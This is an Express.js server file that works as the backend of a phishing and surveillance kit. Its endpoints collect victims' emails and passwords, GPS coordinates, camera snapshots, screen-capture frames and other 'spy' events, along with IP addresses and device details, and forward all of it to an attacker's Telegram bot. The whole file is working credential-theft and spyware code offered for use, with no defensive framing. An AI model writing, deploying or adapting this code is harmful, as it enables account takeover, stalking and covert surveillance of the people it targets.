require('dotenv').config();
const express = require('express');
const path = require('path');
const fetch = require('node-fetch');

const app = express();
const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID = process.env.CHAT_ID;

app.use(express.json({ limit: '25mb' }));
app.use(express.urlencoded({ extended: true, limit: '25mb' }));
app.use(express.static(path.join(__dirname, 'public')));

// Helper → send message to Telegram
async function sendToBot(text) {
  if (!BOT_TOKEN || !CHAT_ID) {
    console.log('[!] Missing BOT_TOKEN or CHAT_ID');
    return;
  }
  try {
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });
  } catch (e) {
    console.error('[Telegram Error]', e.message);
  }
}

// Helper → send photo (camera captures)
async function sendPhoto(base64, caption) {
  if (!BOT_TOKEN || !CHAT_ID) return;
  try {
    const clean = base64.replace(/^data:image\/\w+;base64,/, '');
    const buffer = Buffer.from(clean, 'base64');
    const form = new (require('form-data').FormData)();
    // fallback if form-data not installed — use URLSearchParams trick
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`;
    const res = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        photo: `data:image/jpeg;base64,${clean}`,
        caption: caption || ''
      })
    });
    if (!res.ok) {
      // Try alternative: send as document
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          document: `data:image/jpeg;base64,${clean}`,
          caption: caption || ''
        })
      });
    }
  } catch (e) {
    console.error('[Telegram Photo Error]', e.message);
  }
}

// ── Credentials endpoint
app.post('/api/login', async (req, res) => {
  const { email, password } = req.body || {};
  const ip =
    req.headers['x-forwarded-for']?.split(',')[0]?.trim() ||
    req.socket.remoteAddress;
  const ua = req.headers['user-agent'] || 'unknown';
  const time = new Date().toISOString();

  const msg = `🔐 <b>New Credentials Captured</b>\n\n` +
    `📧 <b>Email:</b> <code>${email || '—'}</code>\n` +
    `🔑 <b>Password:</b> <code>${password || '—'}</code>\n\n` +
    `🌍 <b>IP:</b> <code>${ip}</code>\n` +
    `📱 <b>Device:</b> <code>${ua}</code>\n` +
    `🕓 <b>Time:</b> <code>${time}</code>`;

  await sendToBot(msg);
  res.json({ ok: true });
});

// ── Location endpoint
app.post('/api/location', async (req, res) => {
  const { lat, lon, accuracy } = req.body || {};
  const msg = `📍 <b>Location Captured</b>\n\n` +
    `Latitude: <code>${lat}</code>\n` +
    `Longitude: <code>${lon}</code>\n` +
    `Accuracy: <code>${accuracy || 'n/a'} m</code>\n` +
    `Map: https://maps.google.com/?q=${lat},${lon}`;
  await sendToBot(msg);
  res.json({ ok: true });
});

// ── Camera endpoint
app.post('/api/camera', async (req, res) => {
  const { image, facing, label } = req.body || {};
  await sendPhoto(image, `📸 <b>Camera Capture</b> — ${label || facing || 'front'}`);
  res.json({ ok: true });
});

// ── Screen / general spy event
app.post('/api/event', async (req, res) => {
  const { type, data } = req.body || {};
  const msg = `🕵️ <b>Event:</b> ${type}\n<code>${JSON.stringify(data).slice(0, 3000)}</code>`;
  await sendToBot(msg);
  res.json({ ok: true });
});
// ── Screen-capture frame endpoint
app.post('/api/screen', async (req, res) => {
  const { image, ts } = req.body || {};
  if (!image || !image.startsWith('data:image')) {
    return res.status(400).json({ ok: false });
  }
  const ip =
    req.headers['x-forwarded-for']?.split(',')[0]?.trim() ||
    req.socket.remoteAddress;
  await sendPhoto(image, `🖥️ <b>Screen capture</b>\nIP: <code>${ip}</code>\nTime: <code>${new Date(ts || Date.now()).toISOString()}</code>`);
  res.json({ ok: true });
});
// ── Keep-alive
app.get('/health', (_, res) => res.json({ status: 'ok', time: Date.now() }));

app.listen(PORT, () => {
  console.log(`✅ Server running on http://localhost:${PORT}`);
  console.log(`   BOT_TOKEN: ${BOT_TOKEN ? 'set' : 'MISSING'}`);
  console.log(`   CHAT_ID:   ${CHAT_ID ? 'set' : 'MISSING'}`);
});